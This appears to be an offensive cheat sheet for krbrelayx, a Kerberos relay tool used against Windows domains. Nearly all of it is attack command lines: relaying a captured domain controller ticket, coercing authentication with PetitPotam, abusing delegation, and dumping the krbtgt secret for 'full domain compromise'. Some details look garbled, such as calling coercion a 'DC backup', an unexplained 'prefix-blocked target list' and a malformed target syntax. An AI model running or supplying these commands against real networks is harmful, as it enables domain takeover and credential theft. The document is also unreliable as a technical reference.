# Introduction
+ krbrelayx is a tool-kit for relaying Kerberos tickets — the modern abuse technique for unconstrained / resource-based delegation.
+ Listens for incoming Kerberos authentication, extracts the credential, and reuses it against chosen services (SMB, LDAP, HTTP) instead of NTLM.
+ Classic combo: trigger a DC backup (Printerbug / PetitPotam / DFSCoerce) to a host with unconstrained delegation, then use krbrelayx to steal and replay the DC's TGT.

# Commands
1. **Stand up a listener that will relay the incoming ticket, keyed by an AES / RC4 secret:**
```bash
$ krbrelayx.py -aesKey 'aabbcc…' -dc-ip 192.168.1.5
```
+ the AES/RC4 hash of the machine or delegated account is what allows the relay attack to decode the TGT.

2. **Target a domain controller and dump its secrets after catching its TGT:**
```bash
$ krbrelayx.py -dc-ip 192.168.1.5 -t 'CIFS/dc01.corp.local' -aesKey '<aes-key-of-the-delegated-machine>'
```

3. **Combine with PetitPotam to force the DC to authenticate to us first (unconstrained delegation abuse):**
```bash
$ python3 PetitPotam.py -d corp.local -u user -p 'Passw0rd!' 10.10.10.10 dc01.corp.local
$ krbrelayx.py -aesKey '<DC hash or key from a monitored machine account>'
```
+ then triggers `secretsdump.py -just-dc-user 'CORP/krbtgt'`.

4. **Resource-based constrained delegation (RBCD) variant:**
```bash
$ krbrelayx.py -aesKey '<machine-account-key>' -t 'CIFS/target.corp.local' -domain corp.local
```

5. **Use a password instead of a hash, with a prefix-blocked target list:**
```bash
$ krbrelayx.py -p 'Passw0rd!' -domain corp.local -no-dump -t 'HTTP/target.corp.local'
```

## Options
+ *-aesKey*  : AES256 key of the account being spoofed / delegated (or use -hashes for RC4).
+ *-dc-ip*   : domain controller to contact.
+ *-t*       : chosen service `scheme//host` to relay credentialed auth to (repeatable).
+ *-domain*  : fully-qualified target domain.
+ *-dump* / *-no-dump* : after a successful relay, dump the target's credentials (default on).
+ *-v*       : verbose output of every relayed authentication.

## Notes
+ Install from git: `git clone https://github.com/dirkjanm/krbrelayx` and `pip install -r requirements.txt` (impacket is a dependency).
+ On Kali/Arch: not packaged — run from the cloned repo; install impacket via `apt install python3-impacket` / `pip install impacket`.
+ Needs the delegated or machine account's AES/RC4 key — often combined with abusing unconstrained delegation or machine accounts.
+ Pairs naturally with PetitPotam / Printerbug triggers and `secretsdump` for full domain compromise.
+ Even outside delegation abuse, the tool can just sniff for Kerberos auth flowing where it shouldn't.
